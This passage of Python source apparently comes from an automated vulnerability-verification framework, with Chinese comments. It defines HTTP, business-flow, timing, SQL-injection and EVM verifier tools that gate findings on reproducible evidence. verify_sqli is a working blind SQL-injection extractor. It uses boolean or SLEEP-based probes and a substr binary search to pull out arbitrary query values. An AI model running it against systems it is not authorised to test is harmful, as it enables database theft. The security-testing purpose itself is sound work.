    ej = _jsonish(expect_json) if expect_json else None
    reps = max(1, min(5, int(repeat or 1)))
    # Login/session chains have dedicated verifiers.  Never let verify_http
    # prove "account takeover" from a password POST or from negative text such
    # as "用户名或密码错误": real task t_1a2cb2a88f1 used exactly that text as
    # expect_contains and wrongly promoted the phpMyAdmin finding.
    from urllib.parse import urlsplit as _urlsplit_vh

    _vpath = ((_urlsplit_vh(str(url or "")).path or "").rstrip("/").lower() or "/")
    _login_endpoint = bool(re.search(
        r"(?:^|/)(?:do)?(?:login|log-in|signin|sign-in|signon|auth)(?:\.php)?$",
        _vpath, re.I))
    _vbody = f"{body or ''}\n{json_body or ''}".lower()
    _has_pw = bool(re.search(
        r"[\"']?(?:password|passwd|pwd|pass|pma_password)[\"']?\s*[:=]", _vbody, re.I))
    _neg_expect = re.compile(
        r"用户名或密码错误|密码错误|登录失败|认证失败|账号(?:或密码)?错误|"
        r"access\s+denied|invalid\s+(?:credentials?|password)|wrong\s+password|"
        r"incorrect\s+(?:password|credentials?)|login\s+failed|"
        r"not\s+found|forbidden|\b40[13]\b", re.I)
    _vhint = ("verify_http 检测到登录请求或登录失败文案：登录/会话/接管链请改用 "
              "verify_takeover(login_url, username, password, protected_url, expect_contains, "
              "username_field, password_field, finding_id=N)，已有凭据时用 list_credentials + "
              "verify_session(credential_id, url, finding_id=N)。200 登录页、302 跳转、"
              "“用户名或密码错误”等登录失败文案是负向对照，不能作为漏洞复现或接管证明。")
    if str(method or "").upper() == "POST" and _login_endpoint and _has_pw:
        return json.dumps({"kind": "http", "verdict": "unknown", "url": url,
                           "repeats": reps, "results": [], "control": None,
                           "writeback": None, "exchange_refs": [],
                           "hint": _vhint, "note": _vhint}, ensure_ascii=False)[:12000]
    if _login_endpoint and str(expect_contains or "").strip() and _neg_expect.search(str(expect_contains)):
        return json.dumps({"kind": "http", "verdict": "unknown", "url": url,
                           "repeats": reps, "results": [], "control": None,
                           "writeback": None, "exchange_refs": [],
                           "hint": _vhint, "note": _vhint}, ensure_ascii=False)[:12000]
    has_expect = bool(expect_status or expect_contains or expect_not_contains or expect_json)
    has_content_expect = bool(expect_contains or expect_not_contains or expect_json)
    results: list[dict[str, Any]] = []
    texts: list[str] = []
    response_meta: list[tuple[int, int, str, dict[str, Any]]] = []
    observed: list[tuple[int, str]] = []
    ok_all = has_expect
    for _ in range(reps):
        r = await _http_full(ctx, method, url, headers=headers or {}, body=body,
                             json_body=jb, timeout=float(timeout_s or 25))
        if not r.get("ok"):
            results.append({"ok": False, "error": r.get("error")})
            ok_all = False
            continue
        text = str(r.get("text") or "")
        observed.append((int(r.get("status") or 0), text))
        obj = _jsonish(text)
        notes: list[str] = []
        if not has_expect:
            notes.append("未提供任何期望判据（expect_status/expect_contains/"
                         "expect_not_contains/expect_json）；单看 HTTP 成功不构成复现")
        if int(expect_status or 0) and int(r.get("status") or 0) != int(expect_status):
            notes.append(f"status={r.get('status')} != {expect_status}")
        if expect_contains and expect_contains not in text:
            notes.append("缺少期望文本")
        if expect_not_contains and expect_not_contains in text:
            notes.append("出现了不应出现的文本")
        if isinstance(ej, dict):
            if not isinstance(obj, dict):
                notes.append("响应不是 JSON 对象，无法校验 expect_json")
            else:
                for k, v in ej.items():
                    if obj.get(k) != v:
                        notes.append(f"json.{k} != {v!r}")
        ok = not notes
        ok_all = ok_all and ok
        results.append({"ok": ok, "status": r.get("status"), "len": len(text),
                        "notes": notes, "body": text[:300]})
        if ok:
            texts.append(text)
            response_meta.append((int(r.get("status") or 0), len(text), text,
                                  dict(r.get("headers") or {})))
    writeback: dict[str, Any] | None = None
    exchange_refs: list[str] = []
    _gate_rejected = False
    # Oracle-quality execution gate: a 200 login page or a diff that is only
    # random CSRF/__hash__ token noise is NOT reproduced evidence.
    if ok_all and texts:
        with contextlib.suppress(Exception):
            from qsight.core import oracle_quality as _oq
            _qs = _oq.classify_diff(texts[0], texts[-1]) if len(texts) > 1 else _oq.classify_diff("", texts[0])
            if _qs.get("verdict") in ("login_gate_noise", "random_token_noise"):
                ok_all = False
                _gate_rejected = True
                results.append({"ok": False, "status": response_meta[0][0] if response_meta else 0,
                                "len": len(texts[0]), "notes": [
                                    f"oracle_quality:{_qs.get('verdict')} — {_qs.get('reason', '')}"],
                                "body": texts[0][:300]})
            _cmd = _oq.assess_command_evidence(texts[0])
            if _cmd.get("noise"):
                ok_all = False
                _gate_rejected = True
                results.append({"ok": False, "status": response_meta[0][0] if response_meta else 0,
                                "len": len(texts[0]), "notes": [
                                    f"oracle_quality:{_cmd.get('verdict')} — {_cmd.get('reason', '')}"],
                                "body": texts[0][:300]})
            with contextlib.suppress(Exception):
                from qsight.core import gate_assertions as _ga_v
                _ga = await _ga_v.evaluate(ctx.store, ctx.task_id, texts[0],
                                           scope="rce" if "uid=" in texts[0] else "general")
                if _ga.get("reject"):
                    ok_all = False
                    _gate_rejected = True
                    results.append({"ok": False, "status": response_meta[0][0] if response_meta else 0,
                                    "len": len(texts[0]), "notes": [
                                        f"gate_assertion:{_ga.get('name')} — {_ga.get('reason', '')}"],
                                    "body": texts[0][:300]})
    if _gate_rejected and finding_id:
        with contextlib.suppress(Exception):
            from qsight.core import belief_graph as _bg_v
            await _bg_v.invalidate_finding(
                ctx.store, ctx.task_id, int(finding_id),
                "verify_http 被 oracle/gate assertion 否决")
    control_result: dict[str, Any] | None = None
    if control_url and expect_contains:
        try:
            cr = await _http_full(ctx, "GET", control_url, headers=headers or {},
                                  timeout=float(timeout_s or 25))
            ct = str(cr.get("text") or "")
            hit = bool(cr.get("ok") and expect_contains in ct)
            control_result = {"url": control_url, "ok": bool(cr.get("ok")),
                              "status": cr.get("status"), "hit": hit}
            if hit:
                ok_all = False
                results.append({"ok": False, "status": cr.get("status"), "len": len(ct),
                                "notes": ["paired_control: control_url 也命中 expect_contains；不是漏洞"],
                                "body": ct[:300]})
        except Exception as exc:                                      # noqa: BLE001
            control_result = {"url": control_url, "ok": False, "error": str(exc)[:160]}
    if ok_all and response_meta:
        import hashlib

        status0, len0, text0, _ = response_meta[0]
        sha0 = hashlib.sha1(text0.encode("utf-8", "replace")).hexdigest()
        parts: list[str] = []
        if expect_status:
            parts.append(f"status={expect_status}")
        if expect_contains:
            parts.append(f"contains={expect_contains[:80]!r}")
        if expect_not_contains:
            parts.append(f"not_contains={expect_not_contains[:80]!r}")
        if expect_json:
            parts.append(f"json={expect_json[:100]}")
        criteria = "；".join(parts) or "无"
        # Quotes must be verbatim response text (evidence_quotes / ProofObject).
        quotes: list[str] = []
        if expect_contains:
            for line in str(expect_contains).splitlines():
                if len(line.strip()) >= 4:
                    quotes.append(line.strip()[:240])
        for text in texts:
            for line in str(text).splitlines():
                line = line.strip()
                if len(line) >= 4 and (expect_contains and expect_contains in line
                                       or len(quotes) < 2):
                    if line[:240] not in quotes:
                        quotes.append(line[:240])
                if len(quotes) >= 5:
                    break
            if len(quotes) >= 5:
                break
        if not quotes and len(text0.strip()) >= 4:
            quotes.append(text0.strip()[:240])
        quotes = quotes[:6]
        detail = (f"verify_http 重复 {reps} 次命中期望判据（{criteria}）："
                  f"HTTP {status0} len={len0} sha1={sha0[:16]} body={text0[:180]!r}")
        positive = (f"重复 {reps} 次请求全部命中期望判据（{criteria}）；"
                    f"观测 HTTP {status0} len={len0} sha1={sha0[:16]}；"
                    f"响应片段 {text0[:200]!r}")[:900]
        if expect_not_contains:
            negative = (f"负向判据：响应中未出现 {expect_not_contains[:100]!r}"
                        "（若出现则 verdict=unknown、不写回）。")
        else:
            negative = (f"对照判据：任一期望不满足（非 {expect_status or '期望'} 状态/"
                        "缺少期望文本/JSON 不符）时 verdict=unknown 且不写回；"
                        "本次重放未出现负向命中。")
        oracle = (f"黑盒内容 oracle：同一请求重复 {reps} 次得到稳定响应指纹"
                  f"（HTTP {status0}, len={len0}, sha1={sha0[:16]}），且满足内容判据"
                  f"（{criteria}）；HTTP 状态码本身不构成证明。")
        # A status-only match is not proof_level>=3; the bridge records a gap.
        proof_level = 3 if has_content_expect else 2
        payloads = [
            _exchange_payload(
                method=method, url=url, status=status, req_body=(json_body or body),
                resp_body=text, req_headers=headers or {},
                resp_headers=resp_headers)
            for status, _ln, text, resp_headers in response_meta
        ]
        writeback = await _bridge_verify_success(
            ctx, finding_id, source="verify_http", url=url,
            exchange_payloads=payloads, success_detail=detail,
            positive=positive, negative=negative, oracle=oracle,
            evidence_quotes="\n".join(quotes), proof_level=proof_level,
            note=f"verify_http 独立复现：{detail[:300]}",
            minimal_request=f"{str(method or 'GET').upper()} {url} "
                            f"body={(json_body or body)[:500]}",
            scope_asset=url, retests=[f"verify_http: repeats={reps}, criteria={criteria}"],
            extra={"url": url, "method": str(method or 'GET').upper(),
                   "criteria": parts, "repeat": reps})
        exchange_refs = list(writeback.get("exchange_refs") or [])
        with contextlib.suppress(Exception):
            from qsight.core import evidence_integrity as _ei_f
            await _ei_f.attach_finding(ctx.store, ctx.task_id, int(finding_id or 0), exchange_refs)
            from qsight.core import prefix_tail as _pt_f
            await _pt_f.append(ctx.store, ctx.task_id, "verify",
                               {"source": "verify_http", "url": url, "finding_id": int(finding_id or 0)})
            from qsight.core import fact_state as _fs_v
            _pid = str(writeback.get("proof_id") or writeback.get("proof") or "")
            await _fs_v.ingest(
                ctx.store, ctx.task_id,
                f"finding {finding_id} verified proof={_pid}",
                source_kind="proof", source_id=int(finding_id or 0),
                evidence_refs=exchange_refs + ([_pid] if _pid else []),
                subject=f"finding:{int(finding_id or 0)}", predicate="finding_state",
                value=f"verified/{_pid or 'proof'}"[:180], status="active",
                confidence=0.9)
    _login_like = any(
        (300 <= _st < 400) or bool(_SESSION_LOGIN_PAGE_RE.search(_body[:6000]))
        for _st, _body in observed)
    _chain_hint = ""
    if (not ok_all) or _login_like:
        _chain_hint = (
            "检测到登录页或 3xx 跳转（如 302），或本次期望未命中：不要继续用 "
            "http_request/verify_http 反复撞登录。账号登录/接管/认证后链路优先改用 "
            "verify_takeover(login_url, username, password, protected_url, expect_contains, "
            "finding_id=N)；已有凭据时先 list_credentials 取 id，再调用 "
            "verify_session(credential_id, url, finding_id=N)。"
            "200 登录页/302 跳转/重置回显均不能证明会话。")
    _note = ("命中期望判据，已附 exchange 证据并尝试经 proof gate 升级 "
             "linked finding；writeback.gate 为 verified 或 gap"
             if ok_all else
             "未命中/缺少期望判据；没有 reproduced 结论")
    if _chain_hint:
        _note = f"{_note} {_chain_hint}"
    return json.dumps({"kind": "http", "verdict": "reproduced" if ok_all else "unknown",
                       "url": url, "repeats": reps, "results": results,
                       "control": control_result,
                       "writeback": writeback, "exchange_refs": exchange_refs,
                       "hint": _chain_hint, "note": _note},
                      ensure_ascii=False)[:12000]


class VerifyBusinessArgs(BaseModel):
    base_url: str = Field(default="", description="目标基址")
    steps_json: str = Field(default="[]", description="business_flow 的步骤 JSON（含 expect）")
    headers: dict[str, str] = Field(default_factory=dict, description="共享请求头/会话")
    timeout_s: float = Field(default=30.0, description="单步超时秒")
    finding_id: int = Field(default=0, description="可选：验证通过时回写该 finding（需另一条意图独立复核）")


async def verify_business(ctx: Any, base_url: str = "", steps_json: str = "[]",
                          headers: dict[str, str] | None = None,
                          timeout_s: float = 30.0, finding_id: int = 0) -> str:
    """用 business_flow 的不变量/期望判据做独立业务验证（薄包装，返回结构化 verdict）。"""
    from qsight.core.capability_tools import business_flow

    raw = await business_flow(ctx, base_url=base_url, steps_json=steps_json,
                              headers=headers or {}, timeout_s=timeout_s)
    try:
        d = json.loads(raw)
    except Exception:                                         # noqa: BLE001
        return json.dumps({"kind": "business", "verdict": "unknown", "error": raw[:400]},
                          ensure_ascii=False)
    try:
        steps_def = json.loads(steps_json or "[]")
    except Exception:                                         # noqa: BLE001
        steps_def = []
    if not isinstance(steps_def, list):
        steps_def = []
    expects = [st.get("expect") for st in steps_def
               if isinstance(st, dict) and isinstance(st.get("expect"), dict)
               and st.get("expect")]
    has_expect = bool(expects)
    has_content_expect = any(
        any(k in e for k in ("contains", "not_contains", "json"))
        for e in expects if isinstance(e, dict))
    ok = bool(d.get("ok")) and has_expect
    steps_out = [x for x in (d.get("steps") or []) if isinstance(x, dict)]
    payloads: list[dict[str, Any]] = []
    quotes: list[str] = []
    try:
        from urllib.parse import urljoin
    except Exception:                                         # noqa: BLE001
        urljoin = None  # type: ignore[assignment]
    for idx, x in enumerate(steps_out):
        n = int(x.get("n") or idx + 1)
        st = steps_def[n - 1] if 0 <= n - 1 < len(steps_def) and isinstance(
            steps_def[n - 1], dict) else {}
        method = str(st.get("method") or "GET").upper()
        u = str(x.get("url") or st.get("url") or "")
        if not u:
            path = str(st.get("path") or "/")
            if base_url and urljoin:
                u = urljoin(str(base_url).rstrip("/") + "/", path.lstrip("/"))
            else:
                u = path
        req_body = (json.dumps(st.get("json"), ensure_ascii=False)
                    if isinstance(st, dict) and "json" in st
                    else str(st.get("body") or "") if isinstance(st, dict) else "")
        body = str(x.get("body") or "")
        status = int(x.get("status") or 0)
        record = body if len(body.strip()) >= 4 else (
            f"HTTP {status} len={int(x.get('len') or 0)} ok={bool(x.get('ok'))} "
            f"note={str(x.get('note') or '')}")
        payloads.append(_exchange_payload(
            method=method, url=u, status=status, req_body=req_body,
            resp_body=record, req_headers=headers or {}))
        if len(record.strip()) >= 4 and record.strip()[:240] not in quotes:
            quotes.append(record.strip()[:240])
    writeback: dict[str, Any] | None = None
    exchange_refs: list[str] = []
    if ok:
        expects_summary = "; ".join(
            f"step{i + 1}:{json.dumps(e, ensure_ascii=False)[:120]}"
            for i, e in enumerate(expects))[:500]
        steps_summary = "; ".join(
            f"#{x.get('n')} {x.get('label') or ''} status={x.get('status')} ok={x.get('ok')}"
            for x in steps_out[:8])[:500]
        detail = (f"verify_business {int(d.get('finished') or 0)}/{int(d.get('total') or 0)} 步"
                  f"全部满足 expect；{steps_summary}")
        positive = (f"业务序列 {len(steps_out)} 步全部通过 expect 判据：{expects_summary}；"
                    f"观测：{steps_summary}")[:900]
        negative = (f"任一 expect 判据不满足时 business_flow.ok=false、verdict=unknown 且不写回；"
                    f"本次 {len(expects)} 条 expect 均未失败。")[:900]
        oracle = ("业务不变量 oracle：按顺序重放真实业务步骤，并要求各步 expect"
                  "（状态码/响应内容/JSON 字段）成立；单步 200 不足以通过，"
                  "依赖业务状态/数据不变量作为判据。")
        step_urls = [str(x.get("url") or "") for x in steps_out if x.get("url")]
        writeback = await _bridge_verify_success(
            ctx, finding_id, source="verify_business",
            url=(step_urls[-1] if step_urls else base_url),
            hint_urls=(step_urls or ([base_url] if base_url else [])),
            exchange_payloads=payloads, success_detail=detail,
            positive=positive, negative=negative, oracle=oracle,
            evidence_quotes="\n".join(quotes[:6]),
            proof_level=(3 if has_content_expect else 2),
            note=f"verify_business 独立复现：{detail[:300]}",
            minimal_request=f"business_flow base_url={base_url} steps={steps_json[:600]}",
            scope_asset=(base_url or (step_urls[0] if step_urls else "")),
            retests=[f"verify_business: {len(steps_out)} steps ok"],
            extra={"finished": d.get("finished"), "total": d.get("total"),
                   "has_content_expect": has_content_expect})
        exchange_refs = list(writeback.get("exchange_refs") or [])
    return json.dumps({"kind": "business",
                       "verdict": "reproduced" if ok else "unknown",
                       "finished": d.get("finished"), "total": d.get("total"),
                       "steps": [{k: x.get(k) for k in ("n", "label", "ok", "status", "note", "url")}
                                 for x in (d.get("steps") or [])[:12]],
                       "writeback": writeback, "exchange_refs": exchange_refs,
                       "note": ("全部 expect 判据通过；已尝试经 proof gate 升级 linked finding"
                                if ok else
                                "未提供 expect 判据或步骤未全部通过；不构成 reproduced")},
                      ensure_ascii=False)[:12000]


class VerifyTimingArgs(BaseModel):
    url: str = Field(description="可注入的目标 URL")
    method: str = Field(default="POST", description="HTTP 方法")
    headers: dict[str, str] = Field(default_factory=dict, description="请求头/会话")
    baseline_body: str = Field(default="", description="基线 body")
    payload_body: str = Field(default="", description="载荷 body（例如 sleep 注入）")
    count: int = Field(default=3, description="每侧重复次数（1..5）")
    min_delta_ms: int = Field(default=500, description="判定时延差阈值（ms）")
    timeout_s: float = Field(default=30.0, description="单请求超时秒")
    finding_id: int = Field(default=0, description="可选：验证通过时回写该 finding（需另一条意图独立复核）")


async def verify_timing(ctx: Any, url: str = "", method: str = "POST",
                        headers: dict[str, str] | None = None, baseline_body: str = "",
                        payload_body: str = "", count: int = 3, min_delta_ms: int = 500,
                        timeout_s: float = 30.0, finding_id: int = 0) -> str:
    n = max(1, min(5, int(count or 3)))
    base: list[float] = []
    pay: list[float] = []
    payloads: list[dict[str, Any]] = []
    quotes: list[str] = []

    def _collect(r: dict[str, Any], req_body: str) -> None:
        if not r.get("ok"):
            return
        status = int(r.get("status") or 0)
        ms = float(r.get("ms") or 0)
        body = str(r.get("body") or "")
        record = body if len(body.strip()) >= 4 else (
            f"HTTP {status} len={int(r.get('len') or 0)} ms={ms:.0f} (timing sample)")
        payloads.append(_exchange_payload(
            method=method, url=url, status=status, req_body=req_body,
            resp_body=record, req_headers=headers or {}))
        if len(record.strip()) >= 4 and record.strip()[:240] not in quotes:
            quotes.append(record.strip()[:240])

    for _ in range(n):
        rb = await _http_one(ctx, method, url, headers=headers or {}, body=baseline_body,
                             timeout=float(timeout_s or 30))
        rp = await _http_one(ctx, method, url, headers=headers or {}, body=payload_body,
                             timeout=float(timeout_s or 30))
        if rb.get("ok"):
            base.append(float(rb.get("ms") or 0))
            _collect(rb, baseline_body)
        if rp.get("ok"):
            pay.append(float(rp.get("ms") or 0))
            _collect(rp, payload_body)
    mb = statistics.median(base) if base else 0.0
    mp = statistics.median(pay) if pay else 0.0
    ok = bool(base and pay and (mp - mb) >= float(min_delta_ms or 500))
    writeback: dict[str, Any] | None = None
    exchange_refs: list[str] = []
    if ok:
        delta = mp - mb
        detail = (f"verify_timing：payload 中位 {mp:.1f}ms vs 基线 {mb:.1f}ms，"
                  f"delta={delta:.1f}ms ≥ 阈值 {int(min_delta_ms or 500)}ms（n={n}）")
        positive = (f"payload 侧 {n} 次中位耗时 {mp:.1f}ms（样本 {pay}）；"
                    f"基线中位 {mb:.1f}ms；差值 {delta:.1f}ms")[:900]
        negative = (f"基线请求（同 URL/方法/头，仅 body 为 {baseline_body[:120]!r}）"
                    f" {n} 次中位 {mb:.1f}ms；未携带延迟条件的样本未出现该延迟")[:900]
        oracle = ("时间盲 oracle：同一端点在重复请求下，只有携带延迟条件的 payload body "
                  f"稳定比基线慢 ≥{int(min_delta_ms or 500)}ms（中位数），不是单次抖动/"
                  "状态码/长度差异。")
        writeback = await _bridge_verify_success(
            ctx, finding_id, source="verify_timing", url=url,
            exchange_payloads=payloads, success_detail=detail,
            positive=positive, negative=negative, oracle=oracle,
            evidence_quotes="\n".join(quotes[:6]), proof_level=3,
            note=f"verify_timing 独立复现：{detail[:300]}",
            minimal_request=f"{str(method or 'POST').upper()} {url} "
                            f"baseline_body={baseline_body[:300]} "
                            f"payload_body={payload_body[:300]}",
            scope_asset=url,
            retests=[f"verify_timing: count={n}, delta_ms={delta:.1f}"],
            extra={"baseline_median_ms": round(mb, 1),
                   "payload_median_ms": round(mp, 1), "delta_ms": round(delta, 1)})
        exchange_refs = list(writeback.get("exchange_refs") or [])
    return json.dumps({"kind": "timing", "verdict": "reproduced" if ok else "unknown",
                       "baseline_median_ms": round(mb, 1), "payload_median_ms": round(mp, 1),
                       "delta_ms": round(mp - mb, 1), "samples_baseline": base,
                       "samples_payload": pay, "writeback": writeback,
                       "exchange_refs": exchange_refs,
                       "note": "时间盲需要稳定可重复；单次差异不算结论；"
                               "reproduced 已尝试经 proof gate 升级 linked finding"},
                      ensure_ascii=False)[:10000]


class VerifySqliArgs(BaseModel):
    url: str = Field(description="目标 URL；可含 {{cond}} 占位符（会 URL 编码）")
    method: str = Field(default="GET", description="HTTP 方法")
    headers: dict[str, str] = Field(default_factory=dict, description="请求头/会话")
    body_template: str = Field(default="", description="请求 body 模板；包含 {{cond}} 占位符")
    target_expr: str = Field(description="要提取的 SQL 字符串表达式，如 (SELECT flag FROM secret LIMIT 1)")
    mode: str = Field(default="boolean", description="boolean=响应差异盲注；time=时间盲（randomblob/SLEEP）")
    max_len: int = Field(default=48, description="最多提取字符数（1..200）")
    charset: str = Field(default="0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ_{}-!@#$%^&*().,:/+ ",
                         description="候选字符集（按 ASCII 二分比较）")
    count: int = Field(default=1, description="每个判据重复次数（1..3；time 模式建议 2）")
    min_delta_ms: int = Field(default=300, description="时间盲判定阈值（ms）")
    finding_id: int = Field(default=0, description="可选：验证通过时写回该 finding 的 verified 状态（必须来自不同意图）")
    timeout_s: float = Field(default=30.0, description="单请求超时秒")


async def verify_sqli(ctx: Any, url: str = "", method: str = "GET",
                      headers: dict[str, str] | None = None, body_template: str = "",
                      target_expr: str = "", mode: str = "boolean", max_len: int = 48,
                      charset: str = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ_{}-!@#$%^&*().,:/+ ",
                      count: int = 1, min_delta_ms: int = 300, finding_id: int = 0,
                      timeout_s: float = 30.0) -> str:
    """SQL 盲注提取 oracle（布尔/时间）。

    由 worker 提供真实请求模板（body/url 中的 {{cond}}）、目标 SQL 表达式和字符集，
    工具只负责发请求、比对 true/false 基线、按 ASCII 二分提取；不把状态码差异当结论。
    """
    from qsight.core.capability_tools import _http_one
    import hashlib

    mode = str(mode or "boolean").lower()
    if mode not in ("boolean", "time"):
        return json.dumps({"kind": "sqli", "verdict": "unknown",
                           "error": "mode 只能是 boolean 或 time"}, ensure_ascii=False)
    if not target_expr.strip():
        return json.dumps({"kind": "sqli", "verdict": "unknown",
                           "error": "需要 target_expr（SQL 字符串表达式）"}, ensure_ascii=False)
    if "{{cond}}" not in url and "{{cond}}" not in body_template:
        return json.dumps({"kind": "sqli", "verdict": "unknown",
                           "error": "url 或 body_template 需要 {{cond}} 占位符"}, ensure_ascii=False)
    # `verify_sqli` is a read-only oracle, but the underlying request may be a
    # POST/GET password-reset endpoint whose SQL statement is an UPDATE.  Running
    # boolean/time probes there can mass-reset accounts.  Refuse reset/credential
    # endpoints in the SQLi oracle; use a read-only endpoint or a single canary.
    try:
        from qsight.core import safety_fence as _sf_sqli
        _url_path = str(url or "").split("?", 1)[0]
        if (_sf_sqli._RESET_RE.search(_url_path)
                or _sf_sqli._CRED_BODY_STRONG_RE.search(str(body_template or ""))):
            return json.dumps({
                "kind": "sqli", "verdict": "blocked",
                "error": "verify_sqli 不得用于密码重置/改密端点（探测会实际执行 UPDATE，"
                         "可能批量改密）。请改用只读端点、布尔/时间只读 oracle 或单对象 canary。",
            }, ensure_ascii=False)
    except Exception:
        pass
    chars = sorted(set(str(charset or "")))
    if not chars:
        return json.dumps({"kind": "sqli", "verdict": "unknown",
                           "error": "charset 不能为空"}, ensure_ascii=False)
    reps = max(1, min(3, int(count or 1)))
    timeout = float(timeout_s or 30)
    requests = 0

    async def probe(cond: str) -> dict[str, Any]:
        nonlocal requests
        u = url.replace("{{cond}}", quote(cond, safe="")) if "{{cond}}" in url else url
        b = body_template.replace("{{cond}}", cond) if "{{cond}}" in body_template else body_template
        vals: list[dict[str, Any]] = []
        for _ in range(reps):
            requests += 1
            r = await _http_one(ctx, method, u, headers=headers or {}, body=b, timeout=timeout,
                                body_limit=2000)
            vals.append(r)
        oks = [x for x in vals if x.get("ok")]
        if not oks:
            return {"ok": False, "error": vals[0].get("error") if vals else "no response"}
        if mode == "time":
            ms = statistics.median([float(x.get("ms") or 0) for x in oks])
            return {"ok": True, "ms": ms, "status": oks[0].get("status"),
                    "len": oks[0].get("len"),
                    "body": str(oks[0].get("body") or "")}
        # 布尔模式：用状态/长度/响应体摘要做签名
        sigs = [(int(x.get("status") or 0), int(x.get("len") or 0),
                 hashlib.sha1(str(x.get("body") or "").encode("utf-8", "replace")).hexdigest())
                for x in oks]
        return {"ok": True, "sig": sigs[0], "status": oks[0].get("status"),
                "len": oks[0].get("len"), "body": str(oks[0].get("body") or "")}

    t_true = await probe("1=1")
    t_false = await probe("1=2")
    if not t_true.get("ok") or not t_false.get("ok"):
        return json.dumps({"kind": "sqli", "verdict": "unknown",
                           "error": "true/false 基线请求失败",
                           "true": t_true, "false": t_false,
                           "requests": requests}, ensure_ascii=False)[:6000]
    if mode == "boolean":
        if t_true.get("sig") == t_false.get("sig"):
            return json.dumps({"kind": "sqli", "verdict": "unknown",
                               "error": "1=1 与 1=2 响应完全一致，无法作为布尔 oracle",
                               "true": t_true, "false": t_false,
                               "requests": requests}, ensure_ascii=False)[:6000]
        threshold = None
    else:
        delta = float(t_true.get("ms") or 0) - float(t_false.get("ms") or 0)
        if abs(delta) < float(min_delta_ms or 300):
            return json.dumps({"kind": "sqli", "verdict": "unknown",
                               "error": f"时间基线差异不足：{delta:.0f}ms",
                               "true": t_true, "false": t_false,
                               "requests": requests}, ensure_ascii=False)[:6000]
        threshold = (float(t_true.get("ms") or 0) + float(t_false.get("ms") or 0)) / 2

    async def is_true(cond: str) -> tuple[bool, Any]:
        r = await probe(cond)
        if not r.get("ok"):
            return False, r
        if mode == "boolean":
            return r.get("sig") == t_true.get("sig"), r
        return float(r.get("ms") or 0) > float(threshold or 0), r

    def esc_char(ch: str) -> str:
        return ch.replace("'", "''")

    out = ""
    last_r: Any = None
    for pos in range(1, max(1, min(200, int(max_len or 48))) + 1):
        # 先判断该位置是否已经越界
        stop_cond = f"substr(({target_expr}),{pos},1)=''"
        ok, last_r = await is_true(stop_cond)
        if ok:
            break
        lo, hi = 0, len(chars) - 1
        found = None
        while lo <= hi:
            mid = (lo + hi) // 2
            c = chars[mid]
            ok, last_r = await is_true(
                f"substr(({target_expr}),{pos},1)>'{esc_char(c)}'")
            if ok:
                lo = mid + 1
            else:
                hi = mid - 1
        if lo < len(chars):
            found = chars[lo]
        if found is None:
            break
        out += found
    writeback = None
    if out:
        # docs/359 P0-2：提取成功 = 独立复现成功。传/可解析到 linked finding 时走
        # proof gate 升级 verified；proof 不足或没有 linked finding 时写显式 gap。
        writeback = await _promote_sqli_finding(
            ctx, finding_id, url=url, method=method, body_template=body_template,
            target_expr=target_expr, mode=mode, out=out, requests=requests, reps=reps,
            t_true=t_true, t_false=t_false)
    return json.dumps({"kind": "sqli", "verdict": "reproduced" if out else "unknown",
                       "mode": mode, "target_expr": target_expr, "extracted": out,
                       "requests": requests,
                       "true_baseline": t_true, "false_baseline": t_false,
                       "writeback": writeback,
                       "note": "提取值已作为结构化证据回写 linked finding（含正/负对照、oracle、"
                               "证据引用）；若 writeback.gate=gap 则见 activity 的 proof gap。"
                               "time 模式需 target SQL 自行包含 randomblob/SLEEP 延迟表达式"},
                      ensure_ascii=False)[:8000]


class VerifyEvmArgs(BaseModel):
    url: str = Field(description="EVM JSON-RPC 地址")
    method: str = Field(default="eth_call", description="JSON-RPC 方法")
    params_json: str = Field(default="[]", description="JSON-RPC 参数数组")
    expect_contains: str = Field(default="", description="result 字符串应包含")
    expect_result: str = Field(default="", description="result 应完全等于")
    finding_id: int = Field(default=0, description="可选：验证通过时写回该 finding 的 verified 状态（必须来自不同意图）")
    timeout_s: float = Field(default=30.0, description="超时秒")


async def verify_evm(ctx: Any, url: str = "", method: str = "eth_call",
                     params_json: str = "[]", expect_contains: str = "",
                     expect_result: str = "", finding_id: int = 0,
                     timeout_s: float = 30.0) -> str:
    params = _jsonish(params_json) or []
    body = {"jsonrpc": "2.0", "id": 1, "method": str(method or "eth_call"),
            "params": params if isinstance(params, list) else [params]}
    r = await _http_full(ctx, "POST", url, json_body=body, timeout=float(timeout_s or 30))
    if not r.get("ok"):
        return json.dumps({"kind": "evm", "verdict": "unknown", "error": r.get("error")},
                          ensure_ascii=False)
    text = str(r.get("text") or "")
    obj = _jsonish(text) or {}
    result = obj.get("result")
    sres = json.dumps(result, ensure_ascii=False) if not isinstance(result, str) else result
    has_expect = bool(expect_result or expect_contains)
    ok = bool(has_expect) and (not expect_result or sres == expect_result) and (
        not expect_contains or expect_contains in sres)
    writeback = None
    exchange_refs: list[str] = []
    if ok:
        quotes: list[str] = []
        if expect_result and len(expect_result.strip()) >= 4:
            quotes.append(expect_result.strip()[:240])
        if expect_contains and len(expect_contains.strip()) >= 4:
            quotes.append(expect_contains.strip()[:240])
        for line in text.splitlines():
            line = line.strip()
            if len(line) >= 4 and line[:240] not in quotes:
                quotes.append(line[:240])
            if len(quotes) >= 5:
                break
        if not quotes and len(sres.strip()) >= 4:
            quotes.append(sres.strip()[:240])
        detail = (f"verify_evm {method} result={str(sres)[:200]!r} 命中期望"
                  + (f" expect_result={expect_result[:100]!r}" if expect_result else "")
                  + (f" expect_contains={expect_contains[:100]!r}" if expect_contains else ""))
        positive = (f"JSON-RPC {method} 返回 result={str(sres)[:300]!r}，"
                    f"满足 expect_result/expect_contains 判据")[:900]
        negative = ("期望 result 不相等/不包含时 verdict=unknown 且不写回；"
                    "本次返回精确命中期望值。")[:900]
        oracle = ("链上状态 oracle：JSON-RPC 返回的 result 由合约/链上状态决定，"
                  f"精确等于/包含期望值 {str(expect_result or expect_contains)[:120]!r}；"
                  "不是 HTTP 200 或泛化文本。")
        payload = _exchange_payload(
            method="POST", url=url, status=int(r.get("status") or 0),
            req_body=json.dumps(body, ensure_ascii=False), resp_body=text,
            req_headers={"Content-Type": "application/json"},
            resp_headers=dict(r.get("headers") or {}))
        writeback = await _bridge_verify_success(
            ctx, finding_id, source="verify_evm", url=url,
            exchange_payloads=[payload], success_detail=detail,
            positive=positive, negative=negative, oracle=oracle,
            evidence_quotes="\n".join(quotes[:6]), proof_level=3,
            note=f"verify_evm 独立复现：{detail[:300]}",
